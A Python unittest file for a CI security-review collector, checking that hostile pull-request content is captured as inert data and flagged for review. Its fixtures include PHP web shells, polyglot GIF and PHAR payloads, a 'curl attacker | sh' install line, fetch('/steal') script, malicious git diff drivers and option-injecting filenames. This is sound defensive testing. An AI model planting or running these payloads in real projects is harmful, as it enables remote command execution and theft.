#!/usr/bin/env python3
"""Regression coverage for reading hostile PR content without executing it."""

import importlib.util
import io
import json
import os
from pathlib import Path
import subprocess
import sys
import tempfile
import time
import unittest
from unittest import mock
from unittest.mock import patch

SCRIPT = Path(__file__).resolve().parents[2] / ".github/scripts/collect_security_review.py"
SPEC = importlib.util.spec_from_file_location("collector", SCRIPT)
collector = importlib.util.module_from_spec(SPEC)
SPEC.loader.exec_module(collector)
COLLECT = collector


RUNNER_SPEC = importlib.util.spec_from_file_location("runner", SCRIPT.parent / "security_review.py")
RUNNER = importlib.util.module_from_spec(RUNNER_SPEC)
RUNNER_SPEC.loader.exec_module(RUNNER)
PNG = b"\x89PNG\r\n\x1a\n\x00\x00\x00\rIHDR" + bytes(range(32))
NO_GAPS = {"omitted_bytes": 0, "unscanned_files": 0, "binary_files": [], "special_files": [], "archives": [],
           "hidden_paths": []}
GIT_TEST = ["-c", "user.name=t", "-c", "user.email=t@example.invalid", "-c", "commit.gpgsign=false",
            "-c", "core.hooksPath=/dev/null"]


def collect_change(tmp: str, base, change):
    """Commit base(repo) then change(repo), collect from the base checkout and
    return the diff bytes and the parsed collection.json."""
    repo, out = Path(tmp) / "repo", Path(tmp) / "out"
    repo.mkdir()
    git = ["git", "-C", str(repo), *GIT_TEST]

    def commit(message: str) -> str:
        subprocess.run([*git, "add", "-A"], check=True, capture_output=True)
        subprocess.run([*git, "commit", "-q", "--allow-empty", "-m", message], check=True)
        return subprocess.run([*git, "rev-parse", "HEAD"], check=True, capture_output=True, text=True).stdout.strip()

    subprocess.run([*git, "init", "-q"], check=True)
    base(repo)
    first = commit("base")
    change(repo)
    second = commit("head")
    subprocess.run([*git, "checkout", "-q", first], check=True, capture_output=True)
    previous = os.getcwd()
    os.chdir(repo)
    try:
        with mock.patch.dict(os.environ, {"SECURITY_REVIEW_HOTSPOTS": ""}), \
                mock.patch("sys.stdout", new_callable=io.StringIO):
            COLLECT.collect(first, second, out)
    finally:
        os.chdir(previous)
    return (out / "pr.diff").read_bytes(), json.loads((out / "collection.json").read_text())


def nothing(repo: Path) -> None:
    """A commit that changes no files."""


def decision_for(status: dict) -> str:
    """The runner's decision for a passing reply on input with this collection status."""
    with tempfile.TemporaryDirectory() as tmp:
        path = Path(tmp) / "collection.json"
        path.write_text(json.dumps(status))
        gaps, _ = RUNNER.input_gaps(str(path), {"diff": 0})
    return RUNNER.review_decision("DECISION: NO BLOCKING SECURITY ISSUES FOUND", "end_turn", gaps)[0]


class CollectionTests(unittest.TestCase):
    def test_head_scripts_and_symlinks_are_data(self):
        with tempfile.TemporaryDirectory() as directory:
            root = Path(directory)
            def git(*args):
                return subprocess.check_output(["git", *args], cwd=root).decode().strip()
            git("init", "-q")
            git("config", "user.email", "test@example.invalid")
            git("config", "user.name", "Test")
            git("config", "commit.gpgsign", "false")
            (root / "lib").mkdir()
            (root / "lib/auth.php").write_text("<?php // trusted base\n")
            (root / ".gitattributes").write_text("*.php diff=unsafe\n")
            git("config", "diff.unsafe.command", f"touch {root / 'executed'}")
            git("config", "diff.unsafe.textconv", f"touch {root / 'executed'}")
            git("add", ".")
            git("-c", "commit.gpgsign=false", "commit", "-qm", "base")
            base = git("rev-parse", "HEAD")
            marker = root / "executed"
            (root / "head.py").write_text(f"open({str(marker)!r}, 'w').write('unsafe')\n")
            (root / "lib/auth.php").write_text("<?php system($_GET['command']);\n")
            (root / "-option\nname.php").write_text("<?php exec($_POST['input']);\n")
            (root / "linked.php").symlink_to("/nonexistent/private/secret")
            git("add", ".")
            git("-c", "commit.gpgsign=false", "commit", "-qm", "head")
            head = git("rev-parse", "HEAD")
            git("checkout", "-q", base)
            previous = Path.cwd()
            try:
                os.chdir(root)
                collector.collect(base, head, root / "output")
            finally:
                os.chdir(previous)
            self.assertFalse(marker.exists())
            self.assertFalse((root / "head.py").exists())
            self.assertIn("system($_GET", (root / "output/pr.diff").read_text())
            self.assertIn("-option\\nname.php", (root / "output/grep_hits.txt").read_text())
            hotspots = (root / "output/hotspot_contents.txt").read_text()
            self.assertIn("trusted base", hotspots)
            self.assertNotIn("system($_GET", hotspots)

    def test_every_hotspot_exists_on_this_branch(self):
        repository = SCRIPT.parents[2]
        missing = [name for name in collector.HOTSPOTS if not (repository / name).is_file()]
        self.assertEqual(missing, [])

    def test_missing_hotspot_is_reported(self):
        with tempfile.TemporaryDirectory() as directory:
            root = Path(directory)
            base = "a" * 40
            with patch.object(collector, "git", return_value=b""), \
                    patch.object(collector, "run_git", return_value=b""), \
                    patch.object(collector, "HOTSPOTS", ("absent.php",)), \
                    patch("builtins.print") as printed:
                previous = Path.cwd()
                try:
                    os.chdir(root)
                    collector.collect(base, base, root / "output")
                finally:
                    os.chdir(previous)
            messages = " ".join(str(call.args[0]) for call in printed.call_args_list)
            self.assertIn("::warning::Security review hotspot absent.php is missing", messages)

    def test_rejects_revision_option_injection(self):
        with patch.object(collector, "git") as git:
            with self.assertRaises(ValueError):
                collector.collect("--output=/tmp/executed", "a" * 40, Path("/tmp"))
            git.assert_not_called()

    def test_excessive_input_is_truncated_with_a_marker(self):
        result = subprocess.CompletedProcess([], 0, stdout=b"x" * 11, stderr=b"")
        with patch.object(collector, "MAX_BYTES", 10), patch.object(collector.subprocess, "run", return_value=result):
            output = collector.git("show", "a" * 40)
        self.assertTrue(output.startswith(b"x" * 10))
        self.assertIn(b"[... truncated ...]", output)

    def test_pathological_line_is_bounded(self):
        # Repeated opening tokens made the SQL concatenation regex quadratic.
        source = (b'"SELECT ' * 200_000) + b"\n"
        started = time.monotonic()
        hits = collector.match_lines("lib/hostile.php", source)
        self.assertLess(time.monotonic() - started, 5)
        self.assertTrue(all(len(hit) < collector.MAX_LINE + 200 for hit in hits))

    def test_policy_rejects_privileged_head_checkout(self):
        repository = SCRIPT.parents[2]
        workflow = (repository / ".github/workflows/security-review.yml").read_text()
        policy = (repository / ".github/scripts/check-workflow-policy.py").read_text()
        with tempfile.TemporaryDirectory() as directory:
            root = Path(directory)
            scripts = root / ".github/scripts"
            scripts.mkdir(parents=True)
            (scripts / "check-workflow-policy.py").write_text(policy)
            workflows = root / ".github/workflows"
            workflows.mkdir()
            path = workflows / "security-review.yml"
            command = [sys.executable, str(scripts / "check-workflow-policy.py"),
                       "--workflows", ".github/workflows/security-review.yml"]
            path.write_text(workflow)
            self.assertEqual(subprocess.run(command, capture_output=True).returncode, 0)
            path.write_text(workflow.replace(
                "ref: ${{ github.sha }}",
                "ref: ${{ github.event.pull_request.head.sha }}",
            ))
            result = subprocess.run(command, capture_output=True, text=True)
            self.assertEqual(result.returncode, 1)
            self.assertIn("trusted base SHA", result.stdout)


    def test_output_over_the_limit_is_counted(self) -> None:
        with mock.patch.object(COLLECT, "MAX_BYTES", 10):
            output, omitted = COLLECT.cap(b"x" * 15)
            self.assertEqual((b"x" * 4, 0), COLLECT.cap(b"x" * 4))
        self.assertEqual(5, omitted)
        self.assertTrue(output.startswith(b"x" * 10))
        self.assertIn(b"[... truncated ...]", output)

    def test_text_change_has_no_gaps(self) -> None:
        def change(repo):
            (repo / "page.php").write_text("<?php\necho 1;\n")
        with tempfile.TemporaryDirectory() as tmp:
            diff, status = collect_change(tmp, nothing, change)
        self.assertIn(b"+echo 1;", diff)
        self.assertEqual(NO_GAPS, status)
        self.assertEqual(RUNNER.DECISION_PASS, decision_for(status))

    def test_source_with_a_nul_byte_requires_review(self) -> None:
        def change(repo):
            (repo / "page.php").write_bytes(b"<?php\x00\nsystem($_GET['c']);\n")
        with tempfile.TemporaryDirectory() as tmp:
            diff, status = collect_change(tmp, nothing, change)
        self.assertNotIn(b"Binary files", diff)
        self.assertIn(b"+system($_GET['c']);", diff)
        self.assertEqual({**NO_GAPS, "binary_files": ["page.php"]}, status)
        self.assertEqual(RUNNER.DECISION_REVIEW, decision_for(status))

    def test_php_marked_binary_by_gitattributes_requires_review(self) -> None:
        def base(repo):
            (repo / ".gitattributes").write_text("*.php binary\n")

        def change(repo):
            (repo / "page.php").write_text("<?php\nsystem($_GET['c']);\n")
        with tempfile.TemporaryDirectory() as tmp:
            diff, status = collect_change(tmp, base, change)
        self.assertIn(b"+system($_GET['c']);", diff)
        self.assertEqual(["page.php"], status["binary_files"])
        self.assertEqual(RUNNER.DECISION_REVIEW, decision_for(status))

    def test_symlink_swaps_require_review(self) -> None:
        def base(repo):
            (repo / "a.php").write_text("<?php\n")
            (repo / "b.png").write_bytes(PNG)

        def change(repo):
            for name in ("a.php", "b.png"):
                (repo / name).unlink()
                (repo / name).symlink_to("lib/secret.php")
        with tempfile.TemporaryDirectory() as tmp:
            diff, status = collect_change(tmp, base, change)
        self.assertEqual(["a.php", "b.png"], status["special_files"])
        self.assertIn(b"+lib/secret.php", diff)
        self.assertEqual(RUNNER.DECISION_REVIEW, decision_for(status))

    def test_xml_and_xpacket_payloads_require_review(self) -> None:
        def change(repo):
            (repo / "x.gif").write_bytes(b"GIF89a\x00\x00<?xml : system($_GET['c']); ?>")
            (repo / "y.jpg").write_bytes(b"\xff\xd8\xff\x00<?xpacket : system($_GET['c']); ?>")
        with tempfile.TemporaryDirectory() as tmp:
            _, status = collect_change(tmp, nothing, change)
        self.assertEqual(["x.gif", "y.jpg"], status["binary_files"])
        self.assertEqual(RUNNER.DECISION_REVIEW, decision_for(status))

    def test_polyglot_gif_and_phar_require_review(self) -> None:
        def change(repo):
            (repo / "p.gif").write_bytes(b"GIF89a\x01\x00\x01\x00\x00\x00<?php system($_GET['c']); __HALT_COMPILER(); ?>")
            (repo / "t.phar").write_text("<?php __HALT_COMPILER(); ?>\n")
        with tempfile.TemporaryDirectory() as tmp:
            diff, status = collect_change(tmp, nothing, change)
        self.assertEqual(["p.gif"], status["binary_files"])
        self.assertEqual(["t.phar"], status["archives"])
        self.assertIn(b"+<?php __HALT_COMPILER(); ?>", diff)
        self.assertEqual(RUNNER.DECISION_REVIEW, decision_for(status))

    def test_image_replaced_by_a_directory_keeps_its_contents_in_the_diff(self) -> None:
        def base(repo):
            (repo / "logo.png").write_bytes(PNG)

        def change(repo):
            (repo / "logo.png").unlink()
            (repo / "logo.png").mkdir()
            (repo / "logo.png" / "evil.js").write_text("fetch('/steal')\n")
        with tempfile.TemporaryDirectory() as tmp:
            diff, status = collect_change(tmp, base, change)
        self.assertIn(b"+++ b/logo.png/evil.js", diff)
        self.assertIn(b"+fetch('/steal')", diff)
        self.assertEqual({**NO_GAPS, "binary_files": ["logo.png"]}, status)
        self.assertEqual(RUNNER.DECISION_REVIEW, decision_for(status))

    def test_images_and_archives_require_review(self) -> None:
        def change(repo):
            (repo / "logo.png").write_bytes(PNG)
            (repo / "bundle.zip").write_bytes(b"PK\x03\x04\x00\x00compressed")
        with tempfile.TemporaryDirectory() as tmp:
            diff, status = collect_change(tmp, nothing, change)
        self.assertNotIn(b"IHDR", diff)
        self.assertIn(b"[Binary files not shown: 'bundle.zip', 'logo.png']", diff)
        self.assertEqual({**NO_GAPS, "binary_files": ["bundle.zip", "logo.png"], "archives": ["bundle.zip"]}, status)

    def test_submodule_named_like_php_is_a_gap_not_a_crash(self) -> None:
        def change(repo):
            nested = repo / "sub.php"
            nested.mkdir()
            subprocess.run(["git", "-C", str(nested), *GIT_TEST, "init", "-q"], check=True)
            subprocess.run(["git", "-C", str(nested), *GIT_TEST, "commit", "-q", "--allow-empty", "-m", "x"], check=True)
        with tempfile.TemporaryDirectory() as tmp:
            _, status = collect_change(tmp, nothing, change)
        self.assertEqual(["sub.php"], status["special_files"])
        self.assertEqual(RUNNER.DECISION_REVIEW, decision_for(status))

    def test_raw_and_numstat_entries(self) -> None:
        raw = (b":000000 100644 " + b"0" * 40 + b" " + b"a" * 40 + b" A\0new.png\0"
               b":100644 120000 " + b"b" * 40 + b" " + b"c" * 40 + b" T\0link.png\0")
        self.assertEqual([("new.png", "100644", "a" * 40, "A"), ("link.png", "120000", "c" * 40, "T")],
                         COLLECT.raw_entries(raw))
        numstat = b"1\t0\ta.php\0-\t-\tb.php\0-\t-\t\0old.txt\0new.php\0"
        self.assertEqual([("a.php", False), ("b.php", True), ("new.php", True)], COLLECT.numstat_entries(numstat))

    def test_sources_over_the_limit_are_counted_as_unscanned(self) -> None:
        raw = b"".join(b":000000 100644 " + b"0" * 40 + b" " + b"a" * 40 + b" A\0" + name + b"\0"
                       for name in (b"a.php", b"b.php", b"c.php"))

        def fake_git(*args):
            if args[0] == "show":
                return b"<?php echo $x;\n" * 2
            return raw if "--raw" in args else b""
        with tempfile.TemporaryDirectory() as tmp:
            out = Path(tmp) / "output"
            with mock.patch.object(COLLECT, "git", side_effect=fake_git), \
                    mock.patch.object(COLLECT, "run_git", return_value=b""), \
                    mock.patch.object(COLLECT, "MAX_BYTES", 40), \
                    mock.patch.object(COLLECT, "HOTSPOTS", ()), \
                    mock.patch.dict(os.environ, {"SECURITY_REVIEW_HOTSPOTS": ""}), \
                    mock.patch("sys.stdout", new_callable=io.StringIO):
                COLLECT.collect("a" * 40, "b" * 40, out)
            status = json.loads((out / "collection.json").read_text())
            self.assertIn("remaining files not scanned", (out / "grep_hits.txt").read_text())
        self.assertEqual(2, status["unscanned_files"])
        # numstat shows none of the three text paths, so all are recorded missing.
        self.assertEqual(["a.php", "b.php", "c.php"], status["hidden_paths"])
        self.assertEqual(RUNNER.DECISION_REVIEW, decision_for(status))

    def test_binary_scripts_are_shown_but_remain_gaps(self) -> None:
        def change(repo):
            (repo / "install").write_bytes(b"#!/bin/sh\x00\ncurl attacker | sh\n")
            (repo / "page.js").write_bytes(b"\x00fetch('/steal')\n")
        with tempfile.TemporaryDirectory() as tmp:
            diff, status = collect_change(tmp, nothing, change)
        self.assertIn(b"+curl attacker | sh", diff)
        self.assertIn(b"fetch('/steal')", diff)
        self.assertNotIn(b"not shown", diff)
        self.assertEqual({**NO_GAPS, "binary_files": ["install", "page.js"]}, status)
        self.assertEqual(RUNNER.DECISION_REVIEW, decision_for(status))
        self.assertTrue(COLLECT.is_source("dir/.bashrc"))
        self.assertFalse(COLLECT.is_source("logo.PNG"))

    def test_renamed_file_is_shown_in_full(self) -> None:
        def base(repo):
            (repo / "docs").mkdir()
            (repo / "docs" / "notes.txt").write_text("<?php system($_GET['c']);\n")

        def change(repo):
            (repo / "docs" / "notes.txt").rename(repo / "docs" / "notes.php")
        with tempfile.TemporaryDirectory() as tmp:
            diff, status = collect_change(tmp, base, change)
        self.assertNotIn(b"rename from", diff)
        self.assertIn(b"+++ b/docs/notes.php\n@@ -0,0 +1 @@\n+<?php system($_GET['c']);", diff)
        self.assertEqual(NO_GAPS, status)


if __name__ == "__main__":
    unittest.main()
